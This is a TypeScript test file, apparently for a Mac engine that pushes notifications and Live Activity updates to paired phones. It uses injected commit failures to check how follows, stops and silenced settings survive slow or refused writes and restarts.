			// Started anew, nothing is uncertain: a stop that changes nothing tries no commit.
			const commitsBefore = again.storage.commits;
			assert.equal((await again.saved()).error, undefined);
			assert.equal(again.storage.commits, commitsBefore, `${what}: a stop of one never followed tries no commit`);
		} finally {
			await again.close();
		}
	};
	{
		// The phone's own follow, stored and refused.
		const what = "a follow stored and refused at its own commit";
		const store = await onAFailingStore();
		let stored: Record<string, PushSettings>;
		try {
			store.state.running = true;
			broadcast({ event: "needs", items: [] });
			await turn();
			store.storage.storedThenRefused = true;
			const follow = await store.call("pushes.follow", { projectId: "p1", activity: ACTIVITY, on: true }).answer;
			assert.ok(isStorageCommitFailure(follow.error), `${what}: refused with the store's own error, from its own commit`);
			assert.deepEqual(choice!.settings("dev_a").follows, [], `${what}: not followed in memory`);
			assert.deepEqual(await storedFollows(store), p1, `${what}: yet stored, so the next start follows it`);
			await stopRefused(store, what);
			stored = await store.nextStart();
		} finally {
			await store.close();
		}
		await restarted(stored, what);
	}
	{
		// A follow an idle end let go, put back by the end's refusal, and the background save of that stored and refused; then
		// let go again by the next end, whose save meets the failed Session.
		const what = "a follow a refused end put back, its background save stored and refused, then let go again";
		const store = await onAFailingStore();
		let stored: Record<string, PushSettings>;
		try {
			store.state.running = true;
			broadcast({ event: "needs", items: [] });
			await turn();
			store.feature.runsChanged!(new Set([1]));
			assert.equal((await store.call("pushes.follow", { projectId: "p1", activity: ACTIVITY, on: true }).answer).error, undefined);
			store.feature.runsChanged!(new Set());
			flushAhead();
			const end = activityPushes(store.sent, ACTIVITY).at(-1);
			assert.equal(end?.event, "end", "the idle project's activity ended");
			assert.equal((await store.saved()).error, undefined);
			assert.deepEqual(await storedFollows(store), [], `${what}: the end's own save took the follow away`);
			store.storage.storedThenRefused = true;
			let from = store.lines.length;
			assert.equal(choice!.refused(end!.id, "push-later"), true);
			assert.deepEqual(choice!.settings("dev_a").follows, p1, `${what}: the refused end put the follow back`);
			assert.ok((await store.said(from)) !== undefined, `${what}: its background save was refused, said in engine.log`);
			assert.deepEqual(await storedFollows(store), p1, `${what}: yet stored`);
			from = store.lines.length;
			// The first look may only find it idle; the second is past the idle wait and the hold.
			flushAhead();
			flushAhead();
			assert.equal(activityPushes(store.sent, ACTIVITY).at(-1)?.event, "end", `${what}: its end went again`);
			assert.deepEqual(choice!.settings("dev_a").follows, [], `${what}: let go in memory`);
			assert.ok((await store.said(from)) !== undefined, `${what}: and that end's own save failed, said in engine.log`);
			await stopRefused(store, what);
			stored = await store.nextStart();
		} finally {
			await store.close();
		}
		await restarted(stored, what);
	}
	assert.deepEqual(answeredAsKept, [], "a phone's stop answered as kept while the next start still follows it (iphone.md 4.2: \"Your Mac could not save this.\")");
	step("a follow stored and still refused, at the phone's own commit or at the background save of one a refused end put back: the phone's stop is refused as the store's failure, never answered as kept; started again, the engine follows it, and the stop is written");
}

{
	// The same with the stand-ins, on a store that takes writes again: the flag is one, for the whole list, and the next
	// write of the whole list confirmed clears it, a device's own or the background save's (#1254). Until then any stop is
	// written, once; after it, a stop that changes nothing tries no commit, so a healthy store never writes for nothing.
	const A = Buffer.alloc(16, 51).toString("base64url");
	const NEVER = Buffer.alloc(16, 52).toString("base64url");
	const store = { stored: {} as Record<string, PushSettings>, storedThenRefused: false, commits: 0 };
	let saving: Promise<unknown> = Promise.resolve();
	const serial = <T>(step: () => Promise<T>): Promise<T> => {
		const run = saving.then(step);
		saving = run.then(
			() => {},
			() => {},
		);
		return run;
	};
	const commit = async (all: Record<string, PushSettings>) => {
		store.commits += 1;
		store.stored = structuredClone(all);
		if (store.storedThenRefused) {
			store.storedThenRefused = false;
			throw new Error("synthetic commit failure after the commit was stored, for a device's push settings (#1254)");
		}
	};
	const box: { pushes?: Pushes } = {};
	const saved = () =>
		void serial(async () => {
			const all = box.pushes!.all();
			try {
				await commit(all);
			} catch (error) {
				box.pushes!.notWritten();
				throw error;
			}
			box.pushes!.written(all);
		}).catch(() => {});
	const w = world({ devices: ["dev_a", "dev_b"], parts: { serial, commit, saved } });
	box.pushes = w.pushes;
	w.state.conversations.set(1, { projectId: "p1", chat: false });
	w.pushes.needs([]);
	const answer = (device: string, params: Record<string, unknown>) =>
		w.pushes.save(device, "pushes.follow", params).then(
			(result) => ({ result, error: undefined as unknown }),
			(error: unknown) => ({ result: undefined, error }),
		);
	const stored = () => (store.stored.dev_a?.follows ?? []).map((one) => one.activity);
	store.storedThenRefused = true;
	assert.match(String((await answer("dev_a", { projectId: "p1", activity: A, on: true })).error), /synthetic commit failure/, "the follow is refused");
	assert.deepEqual([w.pushes.settings("dev_a").follows, stored()], [[], [A]], "not followed in memory, yet stored");
	let before = store.commits;
	assert.equal((await answer("dev_b", { activity: NEVER, on: false })).error, undefined, "another device's stop of one never followed is written, and kept");
	assert.equal(store.commits, before + 1, "once");
	assert.deepEqual(stored(), [], "and the store, written whole, holds the refused follow no more");
	before = store.commits;
	assert.equal((await answer("dev_a", { activity: A, on: false })).error, undefined);
	assert.equal((await answer("dev_b", { activity: NEVER, on: false })).error, undefined);
	assert.equal(store.commits, before, "after that write, a stop that changes nothing tries no commit");
	// A background save stored and refused, then one confirmed: the first makes any stop a write, the second a read again.
	store.storedThenRefused = true;
	w.pushes.set("dev_b", { needs: false });
	await serial(async () => {});
	before = store.commits;
	assert.equal((await answer("dev_a", { activity: NEVER, on: false })).error, undefined);
	assert.equal(store.commits, before + 1, "after a refused background save, a stop is written");
	store.storedThenRefused = true;
	w.pushes.set("dev_b", { needs: true });
	w.pushes.set("dev_b", { limits: false });
	await serial(async () => {});
	before = store.commits;
	assert.equal((await answer("dev_a", { activity: NEVER, on: false })).error, undefined);
	assert.equal(store.commits, before, "and after a background save confirmed since, it tries no commit");
	step("a write stored and still refused makes any stop a write, once: the next write of the whole list confirmed, a device's own or the background save's, clears it, and a stop that changes nothing then tries no commit");
}

// ---- What a phone turns off silences this Mac at once (#1254, the owner's decision)
//
// A switch turned off, a project quieted or a Live Activity stopped is made in memory as the request comes, before its
// write, and stays there when the write is slow or refused, which the answer still says as the store's failure; the next
// start reads the store as it was until a write keeps it. What a request turns on, a project not quieted and a new follow
// wait for their write. With stand-ins that write as the feature does, each commit held or refused as the test says.
{
	const silenceWorld = (stored: Record<string, PushSettings> = {}) => {
		const store = { stored: structuredClone(stored), commits: 0, gates: [] as { held: Promise<void>; fail: boolean }[] };
		let saving: Promise<unknown> = Promise.resolve();
		const serial = <T>(step: () => Promise<T>): Promise<T> => {
			const run = saving.then(step);
			saving = run.then(
				() => {},
				() => {},
			);
			return run;
		};
		// Each commit takes the next gate, if any: held until it is let go, then refused or stored.
		const commit = async (all: Record<string, PushSettings>) => {
			store.commits += 1;
			const gate = store.gates.shift();
			if (gate !== undefined) await gate.held;
			if (gate?.fail === true) throw new Error("synthetic commit failure, for a device's push settings (#1254)");
			store.stored = structuredClone(all);
		};
		const box: { pushes?: Pushes } = {};
		const saved = () =>
			void serial(async () => {
				const all = box.pushes!.all();
				try {
					await commit(all);
				} catch (error) {
					box.pushes!.notWritten();
					throw error;
				}
				box.pushes!.written(all);
			}).catch(() => {});
		const w = world({ devices: ["dev_a", "dev_b"], parts: { serial, commit, saved } });
		box.pushes = w.pushes;
		w.pushes.load(structuredClone(stored));
		w.pushes.needs([]);
		return {
			...w,
			store,
			/** The next commit held until the function given back is called, and then refused if `fail`. */
			gate(fail: boolean) {
				let release = () => {};
				store.gates.push({ held: new Promise((resolve) => (release = resolve)), fail });
				return release;
			},
			ask: (method: "pushes.set" | "pushes.follow", params: Record<string, unknown>, device = "dev_a") =>
				w.pushes.save(device, method, params).then(
					(result) => ({ result, error: undefined as unknown }),
					(error: unknown) => ({ result: undefined, error }),
				),
			written: () => serial(async () => {}),
			needAlerts: (from = 0) => alerts(w.sentOf("alert", "dev_a", from)).map((push) => push.body.need ?? push.body.type),
		};
	};
	const refusedAsStore = (answer: { error: unknown }) => String(answer.error).includes("synthetic commit failure");
	const notice = { id: "anthropic:5h", name: "Anthropic", plan: "Max", label: "5-hour window", runs: [{}], waiting: 1 };
	{
		// A mixed request, its write held and then refused: what it turns off is silent from the moment it comes; what it turns
		// on never is; the store and the next start as before; asked again once the store takes writes, all of it is kept.
		const t = silenceWorld({ dev_a: { ...ALL_ON, limits: false, quiet: ["p2"] } });
		t.state.ready = false;
		const owed = need({ projectId: "p1" });
		t.pushes.needs([owed]);
		const release = t.gate(true);
		const mixed = t.ask("pushes.set", { needs: false, limits: true, project: { id: "p3", quiet: true } });
		assert.deepEqual(t.pushes.settings("dev_a"), { ...ALL_ON, needs: false, limits: false, quiet: ["p2", "p3"] }, "silenced as it comes, before its write");
		t.state.ready = true;
		t.pushes.needs([owed, need({ projectId: "p1" })]);
		t.pushes.limits([{ ...notice, stage: "reached", reachedAt: t.state.clock + 1 }]);
		assert.deepEqual(t.needAlerts(), [], "while its write is slow: no owed or new need, and no limit, which it turns on");
		release();
		assert.ok(refusedAsStore(await mixed), "refused as the store's failure, never answered as kept");
		const silent = { ...ALL_ON, needs: false, limits: false, quiet: ["p2", "p3"] };
		assert.deepEqual(t.pushes.settings("dev_a"), silent, "once refused: still silent, and nothing it turns on is on");
		t.later(MINUTE);
		assert.deepEqual(t.needAlerts(), [], "and nothing goes after");
		assert.deepEqual(t.store.stored, { dev_a: { ...ALL_ON, limits: false, quiet: ["p2"] } }, "the store as it was");
		const restarted = world();
		restarted.pushes.load(structuredClone(t.store.stored));
		assert.deepEqual(restarted.pushes.settings("dev_a"), { ...ALL_ON, limits: false, quiet: ["p2"] }, "which the next start reads, until a write keeps it");
		// Quieting undone and a switch turned on, refused: neither is made.
		t.gate(true)();
		assert.ok(refusedAsStore(await t.ask("pushes.set", { answers: false, needs: true, project: { id: "p2", quiet: false } })));
		assert.deepEqual(t.pushes.settings("dev_a"), { ...silent, answers: false }, "of a refused request only what it turns off is made");
		const again = await t.ask("pushes.set", { needs: false, limits: true, project: { id: "p3", quiet: true } });
		assert.equal(again.error, undefined, "asked again on a store that takes writes, kept");
		const kept = { ...ALL_ON, needs: false, answers: false, quiet: ["p2", "p3"] };
		assert.deepEqual([again.result, t.pushes.settings("dev_a")], [kept, kept]);
		assert.deepEqual(t.store.stored.dev_a, { ...kept, follows: [] }, "and stored, with the switch the refused request turned off");
		const from = t.state.sent.length;
		t.pushes.limits([{ ...notice, id: "other", stage: "reached", reachedAt: t.state.clock + 1 }]);
		assert.deepEqual(t.needAlerts(from), ["limit"], "limits, written on, go");
		step("a phone's mixed change, its write slow then refused: what it turns off silent at once and after, what it turns on never, the answer the store's failure, the store and next start as before; asked again, kept");
	}
	{
		// Order: a switch turned on, its write held, then turned off while it waits, that write refused. The later silence
		// stands over the earlier change once that is written, so nothing goes while the second waits, nor after it is refused.
		const t = silenceWorld({ dev_a: { ...ALL_ON, needs: false } });
		const first = t.gate(false);
		const second = t.gate(true);
		const on = t.ask("pushes.set", { needs: true });
		const off = t.ask("pushes.set", { needs: false });
		for (let turns = 0; turns < 100 && t.store.commits === 0; turns++) await turn();
		first();
		assert.equal((await on).error, undefined, "the first is written and answered");
		assert.equal(t.pushes.settings("dev_a").needs, false, "but the later silence stands over it while its own write waits");
		t.pushes.needs([need({ projectId: "p1" })]);
		assert.deepEqual(t.needAlerts(), [], "so no need goes");
		second();
		assert.ok(refusedAsStore(await off), "the second refused as the store's failure");
		assert.equal(t.pushes.settings("dev_a").needs, false, "and still off");
		t.pushes.needs([need({ projectId: "p1" })]);
		assert.deepEqual(t.needAlerts(), [], "nor after");
		assert.equal(t.store.stored.dev_a?.needs, true, "the store as the first write left it");
		step("a phone's switch turned on and then off, the second write refused: the later silence stands over the earlier change as soon as that is written, and after the refusal");
	}
	{
		// A stop and the relay's late answers: its activity let go as the stop comes, while its write is held, so neither an
		// update nor an end goes and a refused push puts nothing back; refused, the store and the next start still follow it,
		// and a stop asked again is written. Another activity of the device and another device's follow go on.
		const [A, B] = [Buffer.alloc(16, 71).toString("base64url"), Buffer.alloc(16, 72).toString("base64url")];
		const t = silenceWorld();
		for (const n of [1, 2]) t.state.conversations.set(n, { projectId: `p${n}`, chat: false });
		t.pushes.runs(new Set([1, 2]));
		for (const [device, project, activity] of [["dev_a", "p1", A], ["dev_a", "p2", B], ["dev_b", "p1", A]] as const) {
			assert.equal((await t.ask("pushes.follow", { projectId: project, activity, on: true }, device)).error, undefined);
		}
		t.pushes.needs([need({ projectId: "p1" }), need({ projectId: "p2" })]);
		const update = activityPushes(t.sentOf("activity"), A).at(-1)!;
		assert.equal(update.event, "update");
		const release = t.gate(true);
		const stop = t.ask("pushes.follow", { activity: A, on: false });
		assert.deepEqual([t.pushes.settings("dev_a").follows.map((one) => one.activity), t.pushes.activitiesKept("dev_a")], [[B], [B]], "let go as it comes");
		assert.equal(t.pushes.refused(update.id, "push-later"), true);
		assert.deepEqual(t.pushes.settings("dev_a").follows.map((one) => one.activity), [B], "a late refusal puts nothing back");
		const from = t.state.sent.length;
		t.pushes.runs(new Set());
		t.pushes.needs([]);
		t.later(MINUTE + IDLE_FOR_MS);
		assert.deepEqual(activityPushes(t.sentOf("activity", "dev_a", from), A), [], "no end goes while its write is held");
		assert.deepEqual(activityPushes(t.sentOf("activity", "dev_b", from), A).map((push) => push.event), ["end"], "another device's follow of the same id goes on");
		assert.deepEqual(activityPushes(t.sentOf("activity", "dev_a", from), B).map((push) => push.event), ["end"], "and so does another activity of the device");
		assert.ok(t.store.stored.dev_a?.follows.some((one) => one.activity === A), "the store still follows it");
		release();
		assert.ok(refusedAsStore(await stop), "refused as the store's failure");
		assert.ok(!t.pushes.settings("dev_a").follows.some((one) => one.activity === A), "still let go");
		// B's end asked a save of the whole list while the stop waited: written after it, it keeps the stop too.
		await t.written();
		assert.deepEqual(t.store.stored.dev_a?.follows, [], "the next write of the whole list keeps the stop");
		const before = t.store.commits;
		assert.equal((await t.ask("pushes.follow", { activity: A, on: false })).error, undefined);
		assert.equal(t.store.commits, before, "so the stop asked again changes nothing and tries no commit");
		step("a phone's stop of a Live Activity, its write held then refused: let go as it comes, nothing more goes and a late refusal puts nothing back; another device's and activity's go on; the next write of the whole list keeps it");
	}
	{
		// A silence asked before the stored settings are read stands over them; a revocation while it waits drops it.
		const t = silenceWorld();
		let start = () => {};
		const held = new Promise<void>((resolve) => (start = resolve));
		const early = new Pushes({
			now: () => t.state.clock, devices: () => t.state.devices, ready: () => true, send: () => {}, wake: () => {}, saved: () => {},
			serial: (step) => held.then(step), commit: async () => {}, projectName: () => "P", needSeen: () => true, approvalHidden: () => false,
			conversation: () => undefined, sideChat: () => false, orchestrator: () => undefined,
		});
		const waiting = early.save("dev_a", "pushes.set", { limits: false });
		early.load({ dev_a: { ...ALL_ON, answers: false } });
		assert.deepEqual(early.settings("dev_a"), { ...ALL_ON, limits: false, answers: false }, "a silence before the read stands over what was stored");
		start();
		assert.deepEqual(await waiting, { ...ALL_ON, limits: false, answers: false }, "and is written on it");
		const release = t.gate(false);
		const off = t.ask("pushes.set", { needs: false });
		assert.equal(t.pushes.settings("dev_a").needs, false);
		t.pushes.forget("dev_a");
		release();
		assert.match(String((await off).error), /Only a paired device/, "revoked while it waits: refused");
		assert.deepEqual(t.pushes.settings("dev_a"), ALL_ON, "and nothing of it kept in memory");
		assert.equal((await t.ask("pushes.set", { limits: false }, "dev_b")).error, undefined);
		await t.written();
		assert.deepEqual(Object.keys(t.store.stored), ["dev_b"], "nor in the store after another device's write");
		step("a phone's silence asked before the stored settings are read stands over them; revoked while its write waits, nothing of it is kept");
	}
}

